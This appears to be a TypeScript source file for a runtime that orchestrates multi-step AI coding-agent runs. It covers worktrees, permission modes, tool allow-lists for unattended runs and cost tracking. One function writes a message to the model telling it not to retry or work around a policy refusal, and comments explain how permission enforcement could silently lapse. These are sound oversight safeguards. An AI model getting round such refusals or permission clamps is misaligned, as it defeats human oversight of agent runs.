// Flow runtime — orchestrates step execution by driving the existing
// RunnerManager. One FlowRuntime instance lives in the main process; each
// in-flight FlowRun is a small state machine inside it.
//
// Architecture:
//   - `startRun` mints a FlowRun, sets `state.running` on its first step,
//     and calls `advanceRun`.
//   - `advanceRun` finds the next step to execute, generates a UUID for
//     its backing Conversation, builds a prompt (role + artifact bundle
//     + user prompt + output contract), and calls `runner.send`.
//   - We tap the emit pipeline: every event flowing back from the runner
//     that targets a tracked step conversation feeds `handleStreamEvent`.
//     That accumulates assistant text + watches for the `running:false`
//     terminator that means "the model is done talking for now."
//   - On finish, we try to extract the artifact (parse `<output
//     name="…">…</output>` from the accumulated text). If the extraction
//     succeeds the artifact lands in the run's map and we advance; if
//     not, the step's onFail policy decides.
//
// Step conversations are minted with `hidden: true` so they don't pollute
// the sidebar but are otherwise normal Conversations that the existing
// runner pipeline drives.

import { codexReachesBedrock, servedByBedrock, toolBatchNote } from '../backends/ergo';
import { SERVER_TOOL, roleRunNote } from '../../shared/org/roleTools';
import { TEST_SYSTEMS_TOOL } from '../../shared/testSystems';
import { removeRunEvidence } from './runEvidence';
import { conflictNote, mergeDefaultInto, mergedNote } from './mergeOnConflict';
import { resolveStepEffect, runGrantCovers, stepGrantAllows, stepOutsideTools } from './stepEffect';
import { teamTaskDir } from './teamsStore';
import { parseRunDigest, RUN_DIGEST_INSTRUCTION } from '../../shared/flows/runDigest';
import { isReadOnlyMcpTool, parseMcpToolName } from '../../shared/flows/mcpTools';
import { inToolScope, mcpServerKey, scopeDenies, scopeRefusal, type ToolScopes } from '../../shared/flows/toolScope';
import { knownMcpTools } from './mcpToolCache';
import { randomUUID } from 'node:crypto';
import { copyFileSync, existsSync, mkdirSync, readFileSync, realpathSync, rmSync, statSync } from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { basename, isAbsolute, join, resolve, sep } from 'node:path';
import { log } from '../diagnostics';
import { rebindMissingBackends } from '../../shared/flows/templateResolver';
import { grantedGitSubcommands, readsOnlyWithin, writesOnlyIn, type ReadOptions } from '../permissionPolicy';
import { fetchesChecked, judgeFetch, judgeFetchResolved, noteSeen, seedOnce, type FetchVerdict } from '../safeFetch';
import { workerFilesDir } from './workerFiles';

/// The file tools a reader's run checks call by call (`FlowRun.readsOnly`).
const READER_CHECKED = new Set(['Write', 'Edit', 'MultiEdit', 'NotebookEdit']);
import { migrateClaudeSessionCwd } from '../history';

import type {
  AppSettings,
  Attachment,
  Backend,
  MainToRendererEvent,
  PermissionMode,
  Project,
  StreamEventKind,
  UUID,
  Workspace,
} from '../../shared/types';
import { PREMIUM_MODELS, friendlyModelLabel, isSupportedPremiumModel, modelSpeed } from '../../shared/modelCatalog';
import { workspaceSymlinkNames } from '../../shared/workspaceNames';
import { preflightRun, formatPreflight, type PreflightResult } from './preflight';
import { filterNoiseFromDiff, isNoisyPath } from './diffFilter';
import { clearAttachments, ensureAttachmentDir, writeAttachment } from './attachments';
import type {
  Flow,
  FlowArtifact,
  FlowRolePreset,
  FlowRun,
  FlowStep,
  FlowStepAttempt,
  FlowWorkerExchange,
} from '../../shared/flows/schema';
import {
  FLOW_USER_PROMPT_REF,
  MAX_RUN_TITLE_LENGTH,
  resolveStepModel,
  resolveRunStepModel,
  effectiveParticipantModel,
  isWorkerRun,
} from '../../shared/flows/schema';
import { ROLE_PROMPTS, resolveSystemPrompt } from '../../shared/flows/roles';
import { flowSandboxed, flowWritableDirs } from '../../shared/flows/sandboxOverrides';
import { extractWorkerQuestion } from '../../shared/flows/workerQuestion';
import type { RunnerManager } from '../runner';
import { loadAllFlows } from './storage';
import {
  baseBranchExistsAsync,
  checkoutAgentLocally as checkoutWorktreeLocally,
  createWorktreeAsync,
  currentBranch,
  detectBaseBranchAsync,
  removeWorktreeAsync,
  runGit,
  runGitAsync,
  worktreeNameTaken,
  listLinkedWorktrees,
} from '../git';
import { branchSlugFromPrompt } from './branchName';
import type { CodePlaces } from './pools';
import { reposNamed, runWords, stepNeedsRepos } from './reposNeeded';
import { launchProgressMessage, launchTimingSummary, MAX_CONCURRENT_WORKTREE_FORKS } from './launchProgress';
import { pooled } from '../pooled';
import { landedOnBase } from '../squashMerged';
import { coordinatorRootPath, ensureCoordinatorSymlinkRoot, removeCoordinatorSymlinkRoot } from '../workspace';
import {
  pendingWorkspaceMembers,
  type WorkspaceMemberRef,
} from '../../shared/flows/workspaceMembers';
import { deleteRun as deleteRunFromDisk, loadAllRuns, saveRun } from './runsStore';
import { changesFromTranscript, describeChange, type RunChange } from '../../shared/flows/runChanges';
import { scrubOutbound } from '../secretScrub';
import { appendRunSummary } from './runSummaryLog';
import { nextRunNumber } from './runNumbers';
import { host } from '../host';
import { getWatchSource, parseWatchReport, type WatchTickReport } from './watch/source';
import { notifyWatch } from './watch/notify';
// Importing this registers the bundled watch source(s) with the registry as a
// side effect. Keep it even though the symbol isn't referenced directly.
import './watch/generic';
import { stepEffortFor } from '../../shared/effort';
import type { AdoptedWorktrees, FlowRunTeam, WatchState, WatchTickLogEntry } from '../../shared/flows/schema';
import { addCostToDay } from '../../shared/flows/costDays';
import { addCostToHour } from '../../shared/flows/costHours';
import { scanStepRisks } from '../../shared/flows/riskScan';
import { hasEverydayMarker } from '../everydayProject';

export interface FlowRuntimeStartArgs {
  flowId: string;
  /// Path the steps will run in. For `runIn: 'cwd'`, this is the project
  /// or workspace root used as-is. For `runIn: 'worktree'`, this is the
  /// SOURCE repo from which a fresh worktree is minted; the runtime
  /// substitutes the worktree path before any step runs.
  projectPath: string;
  userPrompt: string;
  /// Images / files attached to the launch prompt, handed to the step(s)
  /// that read `user_prompt` so the flow can act on a screenshot / spec.
  attachments?: Attachment[];
  /// `cwd` (default): steps run with `projectPath` as their cwd, sharing
  /// the working tree with the user. `worktree`: create a fresh git
  /// worktree (new branch off `baseBranch`) and run there — changes stay
  /// isolated until the user reviews + merges. Only valid when
  /// `projectPath` is a git repo.
  runIn?: 'cwd' | 'worktree';
  /// Base branch to fork the worktree from. Required when
  /// `runIn === 'worktree'`. Ignored otherwise.
  baseBranch?: string;
  /// The worktree/branch name to use instead of one mined from `userPrompt`
  /// (still made unique on collision). Team pieces set it — see teamPieceSlug.
  worktreeName?: string;
  /// With `runIn: 'worktree'`: work in these existing worktrees rather than
  /// forking new ones off `baseBranch`. The run does not own them — see
  /// FlowRun.adoptedWorktree.
  adoptWorktrees?: AdoptedWorktrees;
  /// The launcher's "existing" choice: run in the worktree(s) that already
  /// have this branch checked out. Resolved into `adoptWorktrees` at start.
  existingBranch?: string;
  /// The place among the server's code runs this start already holds
  /// (`CodePlaces`); the run takes it over. Absent, a run in a checkout of
  /// its own waits for one before anything is checked out.
  codePlace?: string;
  /// Set when this run is one item of an Orchestrator batch. Recorded on
  /// the FlowRun so the runtime's run observer can route the run's terminal
  /// state back to the orchestrator (which pumps the next queued item).
  parentOrchestrationId?: UUID;
  /// The orchestration item's human title (the candidate's title), stored
  /// on the run for display when it's surfaced on its own.
  orchestrationItemTitle?: string;
  /// The pushed branch it was started on to add to (FlowRun.continues).
  continues?: string;
  /// Fixing that branch's red build: merge its default branch in even when
  /// it merges cleanly, since the host built the two merged (mergeOnConflict.ts).
  mergeWhenBehind?: boolean;
  /// The repos the pull request it continues is in. Only these get the
  /// default branch merged in: another repo of the workspace that happens to
  /// have a branch of the same name is not this run's to merge.
  mergeRepos?: string[];
  /// Set when a Schedule fired this run. Routes the run's terminal state back
  /// to the scheduler (which clears the overlap guard and notifies).
  scheduleId?: UUID;
  /// The schedule's name at launch time, stored on the run so a scheduled run
  /// found in the sidebar can say who started it — nobody was watching when
  /// it did.
  scheduleName?: string;
  /// Set when an `onFlowComplete` schedule chained this run off another run's
  /// completion. `chainDepth` is the hop count the engine caps at
  /// `MAX_CHAIN_DEPTH`; `chainParentRunId` is the run that triggered it.
  chainDepth?: number;
  chainParentRunId?: UUID;
  /// Set when a Worker shift launched this run. Stored on the FlowRun so the
  /// worker engine can route the terminal state and roll up cost.
  workerId?: UUID;
  workerName?: string;
  /// The team task this run is a piece of — see FlowRun.team.
  team?: FlowRunTeam;
  /// Explicit Worker capability. Missing is false for launches produced by
  /// older workers/orchestrations.
  allowExternalActions?: boolean;
  /// Outside tools you already approved for this run (lower-cased, as
  /// `stepOutsideTools` names them), seeding `FlowRun.externalActionRunGrant`:
  /// you gave a member a tool it was refused, and that click is the OK.
  externalActionGrant?: string[];
  /// Its worker's role tools, and whether they're cleared for this run: see FlowRun.roleTools.
  roleTools?: string[];
  roleToolsCleared?: boolean;
  /// A test run: see FlowRun.trial.
  trial?: boolean;
  /// Its worker's work changes no code: see FlowRun.onlyReads.
  onlyReads?: boolean;
  /// A person approved it before it started: see FlowRun.launchApproved.
  launchApproved?: boolean;
  /// Nobody is watching this run, and the launcher is enforcing its own
  /// permission policy over the event stream (see src/cli/permissions.ts).
  ///
  /// Without this a CLI-launched FLOW run falls through to
  /// `bypassPermissions` in `resolvePermissionMode` — the worker clamp there
  /// is gated on `workerId`, and a flow run has none — and
  /// `backends/claude.ts` then drops `--permission-prompt-tool` entirely. The
  /// result is a run that emits no permission requests at all, so a
  /// `--permissions deny` tap has nothing to answer and silently restrains
  /// nothing. Setting this applies the same `acceptEdits` clamp the worker
  /// boundary uses, which keeps the approval broker wired so the policy is
  /// actually reachable.
  ///
  /// The desktop app never sets it: there IS a human there, and the existing
  /// modes are what they chose.
  /// Start the run with the browser switch on (`FlowRun.chrome`), rather
  /// than waiting for someone to flip it in the run pane. A worker whose
  /// job needs the web sets this — nobody is watching its runs to flip it.
  chrome?: boolean;
  unattended?: boolean;
  /// Tools an unattended run may use, intersected with each step's own
  /// `tools:` list. Only meaningful with `unattended`.
  ///
  /// This is the half that makes the policy real. A step's declared `tools:`
  /// becomes `--allowedTools` (see `enabledTools` below), which PRE-AUTHORISES
  /// those tools at the CLI — they never emit a permission request, so an
  /// event-stream policy can never see, let alone refuse, them. Without the
  /// intersection, `--permissions deny` only governs tools the flow did not
  /// ask for, which is precisely backwards: the dangerous flow is the one that
  /// declares `tools: [Bash]`.
  ///
  /// `[]` (the `deny` policy) means nothing is pre-authorised, so every call
  /// routes through the approval broker and the tap refuses it.
  unattendedAllowedTools?: string[];
  /// Explicit run title, set at launch instead of derived from the prompt.
  /// Only the scheduler uses it: a scheduled prompt never changes, so the
  /// prompt-derived title would be identical for every occurrence.
  title?: string;
}

/// What a policy refusal tells the model. Without the second half it retried
/// the same call, then wrote up the work as blocked by file permissions.
/// A repo's names as its origin's address gives them, lower-cased: `app` and
/// `acme/app` for https://github.com/acme/app.git or git@github.com:acme/app.git.
export function remoteRepoKeys(remote: string | undefined): string[] {
  const parts = (remote ?? '').trim().replace(/\.git\/?$/, '').replace(/\/+$/, '').split(/[/:]/).filter(Boolean);
  if (!parts.length) return [];
  const last = parts[parts.length - 1].toLowerCase();
  return parts.length > 1 ? [last, `${parts[parts.length - 2]}/${parts[parts.length - 1]}`.toLowerCase()] : [last];
}

/// The places a continued run merges the default branch into: those of the
/// pull request's repos (`mergeRepos`, as the host names them), matched on
/// the place's name, its clone's folder, or its origin's address. None
/// matching is a naming mismatch, not "no repo": then every place, so the
/// merge isn't silently skipped.
export function scopeMergePlaces<P extends { name: string; projectPath: string; remote?: string }>(
  places: P[],
  mergeRepos: string[] | undefined,
): { scoped: P[]; unmatched: boolean } {
  if (!mergeRepos?.length) return { scoped: places, unmatched: false };
  const only = new Set(mergeRepos.flatMap((n) => {
    const key = n.trim().toLowerCase();
    return key.includes('/') ? [key, key.split('/').pop()!] : [key];
  }));
  const keys = (p: P) => [p.name.toLowerCase(), basename(p.projectPath).toLowerCase(), ...remoteRepoKeys(p.remote)];
  const scoped = places.filter((p) => keys(p).some((k) => only.has(k)));
  return scoped.length ? { scoped, unmatched: false } : { scoped: places, unmatched: places.length > 0 };
}

export function refusalForModel(why: string): string {
  return (
    `Refused by policy, not by a person: ${why} ` +
    'This is not a file-permission or access problem, and asking again is refused the same way. ' +
    'Do not retry it or work around it. Do what you can without it, and say plainly in your reply ' +
    'which tool you were refused and what it would have let you do.'
  );
}

export function enabledToolsFor(run: Pick<FlowRun, 'unattended' | 'unattendedAllowedTools'>, step: Pick<FlowStep, 'tools'>): string[] {
  if (!run.unattended) return step.tools;
  const allowed = run.unattendedAllowedTools ?? [];
  // The org's `everything` level: the step has what it asks for.
  if (allowed.includes('*')) return step.tools;
  // A narrowed grant, `Bash(git:*)`, stands in for the whole tool: a step
  // asking for Bash gets only the commands the policy names, and the CLI
  // routes any other command to the approval broker, which refuses it.
  return step.tools.flatMap((tool) => {
    if (allowed.includes(tool)) return [tool];
    // A connector tool the step names and that only reads — a tracker
    // search, a list of features — acts on nothing, and the worker was
    // granted the connector. Stripping it left a team piece refused every
    // lookup it was put on the team to make.
    if (tool.startsWith('mcp__') && isReadOnlyMcpTool(tool)) return [tool];
    return allowed.filter((a) => a.startsWith(`${tool}(`) && a.endsWith(')'));
  });
}

export interface FlowRuntimeResumeArgs {
  runId: UUID;
  editedArtifacts?: Record<string, string>;
  /// Force a FAILURE pause to roll forward past the failed step instead of
  /// re-running it — the "override the gate" escape hatch. Ignored on
  /// non-failure pauses. See `resumeRun`.
  override?: boolean;
  /// On an `externalAction` pause: approve the rest of the run's steps that
  /// need only the same outside tools, not just this one. See
  /// `FlowRun.externalActionRunGrant`.
  forRun?: boolean;
  /// On a FAILURE pause whose step hands its failures back to an earlier
  /// step (`on_fail: goto`): run that hand-back once more, after the
  /// automatic retries ran out. `reason` is what the target step is told.
  sendBack?: { reason: string };
}

export interface FlowRuntimeDeleteArgs {
  runId: UUID;
}

export interface FlowWorkerQuestionRequest {
  workerId: UUID;
  workerName?: string;
  flowName: string;
  runTitle?: string;
  projectPath: string;
  userPrompt: string;
  step: Pick<FlowStep, 'id' | 'role' | 'systemPromptOverride' | 'inputs' | 'output'>;
  question: string;
  artifacts: Array<{ name: string; body: string; producedByStepId: string }>;
}

export type FlowWorkerQuestionResult =
  /// `answeredBy` is set when a worker above the owner answered, after the
  /// owner escalated up its reporting chain.
  | { kind: 'answer'; answer: string; answeredBy?: { workerId: UUID; workerName: string } }
  | { kind: 'escalate'; reason: string }
  | { kind: 'error'; error: string };

/// Convert a single-project worktree run into an in-place run after its
/// branch has been checked out in the source project. Kept as a small pure
/// mutation so both the explicit checkout path and startup recovery use the
/// exact same state transition.
///
/// `checkedOut: false` is for a tree that vanished without its branch being
/// checked out (a step that committed elsewhere and removed its own tree):
/// the run still moves to the project so chat can continue, but it must not
/// claim the branch is local.
export function rebindRunToLocalProject(
  run: FlowRun,
  opts: { checkedOut?: boolean } = {},
): { oldProjectPath: string; projectPath: string } | null {
  if (
    !run.worktreePath ||
    !run.sourceProjectPath ||
    (run.workspaceWorktrees?.length ?? 0) > 0
  ) {
    return null;
  }
  const oldProjectPath = run.projectPath;
  run.projectPath = run.sourceProjectPath;
  delete run.worktreePath;
  if (opts.checkedOut ?? true) run.checkedOutLocally = true;
  return { oldProjectPath, projectPath: run.projectPath };
}

/// Move a single-project run whose worktree is gone onto its source project.
///
/// Two ways the tree disappears under a run: `Check out locally` in older
/// builds removed it without updating the record, and a step can commit into
/// the main checkout and delete its own tree. Either way the next participant
/// message would spawn in a missing cwd and fail. The project checkout is the
/// only place left to talk to the run, whatever branch it is on; the run is
/// marked `checkedOutLocally` only when that branch really is the run's.
export function recoverMissingWorktree(run: FlowRun): boolean {
  if (
    !run.worktreePath ||
    !run.sourceProjectPath ||
    existsSync(run.worktreePath) ||
    !existsSync(run.sourceProjectPath)
  ) {
    return false;
  }
  const oldCwd = run.worktreePath;
  const checkedOut =
    !!run.branchName && currentBranch(run.sourceProjectPath).branch === run.branchName;
  if (!rebindRunToLocalProject(run, { checkedOut })) return false;
  migrateRunClaudeSessions(run, oldCwd, run.projectPath);
  log(
    'info',
    'flows.recoverMissingWorktree',
    `rebound run ${run.id} from missing ${oldCwd} to ${run.projectPath}`,
  );
  return true;
}

function migrateRunClaudeSessions(run: FlowRun, fromCwd: string, toCwd: string): void {
  const participants = new Map(
    (run.flowSnapshot.participants ?? []).map((participant) => [participant.id, participant]),
  );
  for (const [participantId, sessionId] of Object.entries(
    run.sessionIdsByParticipant ?? {},
  )) {
    if (participants.get(participantId)?.backend !== 'claude') continue;
    migrateClaudeSessionCwd({ worktreePath: fromCwd, projectPath: toCwd, sessionId });
  }
}

interface StepStreamBuffer {
  /// Accumulated assistant text — concatenated across every `assistant`
  /// event that arrived on this step's conversation, excluding partials.
  assistantText: string;
  /// Running token totals summed from assistant events' usage block.
  /// Stays at zeros if the backend never reports usage.
  usage: { inputTokens: number; outputTokens: number; cacheReadInputTokens: number; cacheCreationInputTokens: number };
  /// Most-recent reported cumulative cost from the CLI's `result` event.
  /// Replaced (not summed) each turn since result.totalCostUSD is itself
  /// cumulative for the conversation.
  costUSD: number;
}

/// Pick a worktree/branch name that's free in EVERY given repo, starting
/// from `base` and appending `-2`, `-3`, … on collision. Workspace runs
/// reuse one name across member repos, so it has to clear all of them —
/// otherwise a clean ticket name like `ABC-1234` run twice would fail the
/// second time instead of becoming `ABC-1234-2`.
function uniqueWorktreeName(repoPaths: string[], base: string, branchPrefix: string): string {
  let name = base;
  let n = 2;
  while (repoPaths.some((p) => worktreeNameTaken(p, name, branchPrefix))) {
    name = `${base}-${n++}`;
  }
  return name;
}

// `workspaceMembersMissingFromRun` / `pendingWorkspaceMembers` live in
// shared/flows/workspaceMembers so the renderer's "adopt these" banner and the
// adoption below can never disagree about what's missing.
export { workspaceMembersMissingFromRun } from '../../shared/flows/workspaceMembers';

/// The worktree(s) a run owns, if any. A workspace run forks one per member
/// project; a single-project run has at most one; a `runIn: 'cwd'` run has
/// none — it shares the project checkout, so there is no isolated tree whose
/// dirtiness belongs to the run rather than to the user.
function runWorktreeTargets(run: FlowRun): Array<{ name: string; worktreePath: string }> {
  if (run.workspaceWorktrees && run.workspaceWorktrees.length > 0) {
    return run.workspaceWorktrees.map((m) => ({ name: m.name, worktreePath: m.worktreePath }));
  }
  if (run.worktreePath) {
    return [{ name: run.flowSnapshot.name, worktreePath: run.worktreePath }];
  }
  return [];
}

/// Count the entries in `git status --porcelain` output. One file per line;
/// the trailing newline must not count as a change.
function countPorcelainFiles(stdout: string): number {
  return stdout.split('\n').filter((l) => l.trim().length > 0).length;
}

/// Parse `git rev-list --count <base>..HEAD` output into a commit count.
/// Fails OPEN to 0: a non-zero exit (base branch not present in this
/// checkout, worktree path gone, not a git dir) or unparsable output must
/// never be read as "there is work at risk here", exactly as a failed
/// `git status` is treated as clean by the callers below. Over-reporting
/// would block eviction and nag on every delete for reasons the user can't
/// see or fix.
function parseCommitCount(result: { stdout: string; exitCode: number }): number {
  if (result.exitCode !== 0) return 0;
  const n = Number.parseInt(result.stdout.trim(), 10);
  return Number.isFinite(n) && n > 0 ? n : 0;
}

/// One tool call a call guard (setCallGuard) is asked about.
export interface CallGuardCall {
  stepId: string;
  tool: string;
  input: string;
  run: Pick<FlowRun, 'id' | 'parentOrchestrationId'>;
}

export class FlowRuntimeImpl {
  private runs = new Map<UUID, FlowRun>();
  /// Reverse index: which run owns this conversation id. With participants,
  /// the same conv id can host multiple steps (one participant runs many
  /// steps), but it still belongs to exactly one run.
  private convIdToRun = new Map<UUID, UUID>();
  /// Per-run buffer for the CURRENTLY-EXECUTING step. Reset at each
  /// step's start so artifact extraction sees only this step's turn,
  /// even when the participant's underlying conversation carries
  /// transcripts from previous steps. Keyed by run id (not conv id)
  /// because participants' convs are shared across steps.
  private stepBuffers = new Map<UUID, StepStreamBuffer>();
  /// Highest cumulative `totalCostUSD` seen for each conversation, so
  /// `accrueRunCost` can charge the RUN only the increment. Keyed by conv id
  /// (not run id) deliberately: a run has one of these per participant, and
  /// summing them is what makes `FlowRun.costUSD` a whole-run figure rather
  /// than one participant's. Dropped with the run's conversation routing.
  private lastConvCostUSD = new Map<UUID, number>();
  /// The model each conversation was last sent to, so `accrueRunCost` can say
  /// which model the dollars went on (`FlowRun.costByModel`).
  private convModel = new Map<UUID, string>();
  private noteConvModel(convId: UUID, backend: string, model: string | undefined): void {
    this.convModel.set(convId, model || backend);
  }
  /// Completion can await an asynchronous cumulative diff. Keep duplicate
  /// terminal events from finalizing the same step twice while it is pending.
  private completingSteps = new Set<string>();
  /// Latest non-partial assistant text per participant, captured from
  /// stream events regardless of run state. Keyed `${runId}:${participantId}`.
  /// Used by `resumeRun` to re-extract a prior step's artifact when the
  /// user has chatted with that participant during a `preStep` pause —
  /// if the participant re-emits an `<output>` block in their reply,
  /// the artifact handed to the next step reflects those refinements.
  private latestAssistantTextByParticipant = new Map<string, string>();
  /// Did the user actually chat with a participant during the current
  /// pre-step pause? Keyed `${runId}:${participantId}`. Set by the
  /// stream observer when an assistant message lands while the run is
  /// paused, consumed (and cleared) by `resumeRun` to decide whether
  /// to round-trip a synthetic "finalize" turn through the prior
  /// step's participant before advancing. Avoids paying for a finalize
  /// call when the user clicked Continue without saying anything.
  private pauseChatHappened = new Set<string>();
  /// Promises waiting for the synthetic finalize turn to fully drain
  /// (`running:false` on the prior participant's conversation). Used by
  /// `finalizeAndAdvance` to block until the conv has actually finished
  /// — not just sent its first assistant message — so the next step
  /// starts on a clean event queue. Keyed `${runId}:${participantId}`.
  /// Resolvers self-clear from the map.
  private finalizeWaiters = new Map<string, () => void>();
  /// Runs currently mid-finalize. Guards against the user clicking
  /// Continue twice while the synthetic finalize turn is still in flight
  /// — without this, a second click would spin up a second finalize and
  /// race the first to extract the artifact.
  private finalizingRuns = new Set<UUID>();
  /// Which step an Ollama conversation was opened for, `convId` →
  /// `${participantId} ${stepId}`. Ollama participants get a fresh
  /// conversation per NEW step (see `executeStep`) because the Ollama path
  /// replays the whole transcript each round, so a shared conv would carry a
  /// finished step's `<output name="…">` contract into the next one. Same
  /// step retrying keeps its conv. In-memory like `retryCounts`; losing it in
  /// a restart just mints a fresh conversation, which is the safe direction.
  private ollamaConvStepKeys = new Map<UUID, string>();
  /// Track how many `goto` retries each step has consumed in a run, so
  /// `on_fail.goto.maxRetries` is respected.
  private retryCounts = new Map<string, number>(); // `${runId}:${stepId}` → count
  /// How many times the current attempt at a step has been nudged to
  /// re-emit a missing `<output>` block. `${runId}:${stepId}` → count,
  /// cleared by `executeStep` so every fresh attempt gets its own nudge.
  private reaskCounts = new Map<string, number>();
  /// The pointer a step's last reply drew that the runtime refused, and why.
  /// `${runId}:${stepId}` → rejection, written by `resolveArtifactBody` and
  /// read by `reaskMissingOutput` so the nudge names the actual problem.
  private pointerRejections = new Map<string, { path: string; reason: PointerRejectionReason }>();
  /// One nudge per attempt. A model that ignores a direct "emit only the
  /// block" instruction twice is not one turn away from complying, and each
  /// round costs the user real tokens.
  private static readonly MAX_MISSING_OUTPUT_REASKS = 1;
  /// Feedback owed to the NEXT execution of a `on_fail.goto` target: why it
  /// got sent back and which artifact holds the details. Set when the jump
  /// is scheduled, consumed (and cleared) by that step's `executeStep`.
  /// One entry per run — a run only ever has one step in flight.
  /// In-memory like `retryCounts`; a restart loses it, which at worst
  /// costs the retried step its feedback preamble.
  private retryFeedback = new Map<UUID, FlowRetryFeedback & { targetStepId: string }>();
  /// A worker's answer owed to the participant that asked it a question.
  /// It is injected into the next attempt's prompt and then consumed.
  private workerAnswerFeedback = new Map<
    UUID,
    { stepId: string; exchangeId: UUID; question: string; answer: string }
  >();
  /// Wired after WorkerEngine is constructed. Kept optional so ordinary
  /// flow runtimes and focused tests do not need a worker dependency.
  private workerSupervisor:
    | ((request: FlowWorkerQuestionRequest) => Promise<FlowWorkerQuestionResult>)
    | null = null;
  private static readonly MAX_WORKER_QUESTION_ROUNDS = 3;

  /// Worktree snapshot (a git tree-ish) captured after each diff-producing
  /// step, so the NEXT diff step can compute only what IT changed rather
  /// than the whole cumulative diff. Outer key is runId; inner key is the
  /// repo: `__single__` for a single-repo run, or the member name for a
  /// workspace run. In-memory only — if it's lost across a restart, the
  /// next diff step falls back to diffing against the run's baseline
  /// commit (i.e. cumulative), which degrades gracefully.
  private diffSnapshots = new Map<UUID, Map<string, string>>();

  /// Optional observer notified on every run state change. The orchestrator
  /// registers here so it can react when a child run (one launched as part
  /// of a batch) reaches a terminal state and pump the next queued item.
  /// Kept as a single callback rather than an event-emitter — there's
  /// exactly one consumer and the runtime stays dependency-free of it.
  private runObserver: ((run: FlowRun) => void) | null = null;

  /// Launch-prompt attachments (images / files) per run, handed to the
  /// step(s) that read `user_prompt`. In-memory only — they're consumed by
  /// the first step at run start; not worth bloating the persisted run JSON
  /// with base64 image data.
  private pendingAttachments = new Map<UUID, Attachment[]>();

  /// Cap on the number of past runs we keep in memory. Once we exceed
  /// this, the oldest done/aborted runs are evicted. Running + paused +
  /// watching runs are NEVER evicted regardless of count (they're load-
  /// bearing). Sized to be generous for a normal session — bump if it's not.
  private static readonly MAX_RETAINED_RUNS = 50;

  /// Same cap, for runs a Worker launched — held separately, and far higher.
  ///
  /// A worker is a standing schedule: one that runs every 8 hours produces
  /// ~90 runs a month on its own, and several workers share the one cap. At
  /// 50 they scroll a user's ordinary flow runs out of memory within days,
  /// and — the reason this exists — a finished shift stops being openable
  /// almost as soon as you'd want to go back to it. Eviction deletes the run
  /// from disk and orphans its (hidden) step conversations, so an evicted
  /// shift can't be read or resumed by anything, ever; only the
  /// orchestration item's `headSha` still points at the code.
  ///
  /// The cost is real and paid in memory and disk: a run JSON runs from tens
  /// of KB to a couple of MB, so a full worker bucket is on the order of
  /// 50MB. Deliberate — a shift you can still talk to next week is worth
  /// more than the space. Bump it down if a heavy-worker profile hurts.
  private static readonly MAX_RETAINED_WORKER_RUNS = 200;

  // ---- Watch engine (post-completion "stewardship tail") -----------------
  /// The single sweep timer that drives ALL watching runs. Lazily started
  /// the first time a run enters `watching` (or on restart if any restored
  /// run is already watching); never one-timer-per-run.
  private watchTimer: ReturnType<typeof setInterval> | null = null;
  /// Accumulated assistant text for the in-flight watch tick, keyed by run
  /// id. Separate from `stepBuffers` because a watch tick is not a step.
  private watchBuffers = new Map<UUID, string>();
  /// Runs with a watch tick currently in flight — guards the sweep against
  /// firing a second tick before the first reply lands.
  private watchTicking = new Set<UUID>();
  /// Conversation the in-flight DETECT tick is running on, keyed by run id.
  /// Deliberately NOT stored in `run.conversationIds`: detect gets a throwaway
  /// conversation, minted fresh per tick and released when the tick drains.
  ///
  /// Detect asks one yes/no question — "is there a new comment worth a reply?"
  /// — and its prompt already carries everything needed to answer it (the
  /// user's instructions, the guardrails, the already-answered id list, a work
  /// summary). Running it on the participant's conversation instead meant every
  /// tick re-sent the entire flow transcript PLUS every prior tick's "nothing
  /// new" report, growing without bound for as long as the watch lived — at the
  /// 60s poll floor, ~1,440 ticks a day each larger than the last. The cheap
  /// `watchModel` made those tokens cost less; it didn't make there be fewer.
  ///
  /// Keeping detect out of `run.conversationIds` also keeps it invisible to the
  /// `sessionConfigured` handler, which resolves a participant by searching that
  /// map — so a detect session can never overwrite the participant's session
  /// pointer and strand the chat panel.
  ///
  /// The ANSWER pass is unchanged: it still runs on the participant's
  /// conversation, so replies stay grounded in the actual work.
  private watchDetectConv = new Map<UUID, UUID>();
  /// Which tier the in-flight tick is on: 'detect' (cheap, every tick) or
  /// 'answer' (premium, only after detect escalates). Keyed by run id.
  private watchPhase = new Map<UUID, 'detect' | 'answer'>();
  /// How often the sweep wakes to check which watching runs are due. Coarse
  /// on purpose: due-ness is decided per run from `lastTickAt + pollIntervalMs`,
  /// so this only bounds scheduling granularity, not the poll cadence.
  private static readonly WATCH_SWEEP_MS = 30_000;
  /// Floor on a watch's poll interval, so a stray tiny value can't hammer
  /// the source's API.
  private static readonly WATCH_MIN_POLL_MS = 60_000;
  /// Default poll cadence when the caller doesn't specify one (10 min).
  private static readonly WATCH_DEFAULT_POLL_MS = 600_000;

  // ---- Step watchdog ----------------------------------------------------
  /// Last time we saw ANY event on the conversation of a run's currently
  /// executing step, keyed by run id. A `running` state is only ever left
  /// by an inbound event (`running: false` → `onStepFinished`), so a step
  /// whose backend dies quietly — or never starts — would otherwise hold
  /// the run (and its sidebar spinner) forever. Stamped when the step is
  /// kicked off and on every event that reaches `observeEvent`.
  private stepActivity = new Map<UUID, number>();
  private stepWatchdogTimer: ReturnType<typeof setInterval> | null = null;
  /// How long a running step may produce nothing at all before we treat it
  /// as dead. Generous: a step can legitimately sit inside one long tool
  /// call (a full test suite, a big build) without emitting anything.
  private static readonly STEP_SILENCE_TIMEOUT_MS = 30 * 60_000;
  /// How often the watchdog wakes. Only armed while a run is executing.
  private static readonly STEP_WATCHDOG_SWEEP_MS = 60_000;

  /// Max combined size of artifact inputs + system prompt we'll feed to a
  /// step's first turn before truncating. Local models choke on huge
  /// contexts; premium models can handle more but we still cap to keep
  /// token bills and round-trip times sane. The runtime emits a system
  /// notice into the step's conversation when truncation kicks in so the
  /// user can see what happened.
  private static readonly PROMPT_BUDGET_PREMIUM = 250_000; // ~62k tokens-ish
  private static readonly PROMPT_BUDGET_OLLAMA = 60_000;   // ~15k tokens-ish

  /// Inputs larger than this get written to disk and referenced by
  /// absolute path so the step's CLI can pull them with its own Read
  /// tool — instead of inlining bytes that would otherwise blow the
  /// prompt budget. Tuned so plan.md / ticket.md / short reviews stay
  /// inline (where they "just work") and only the chunky stuff
  /// (diffs, transcripts) gets attached. Only applies to non-ollama
  /// backends since Ollama's read_file is cwd-scoped and can't reach
  /// the attachment directory.
  private static readonly INLINE_THRESHOLD_BYTES = 20_000;

  /// Brings a repo's clone up to date before a run forks its worktree from
  /// it. The server sets it for the repos it cloned; the desktop leaves a
  /// person's own checkout alone.
  beforeFork?: (repoPaths: string[]) => Promise<void>;
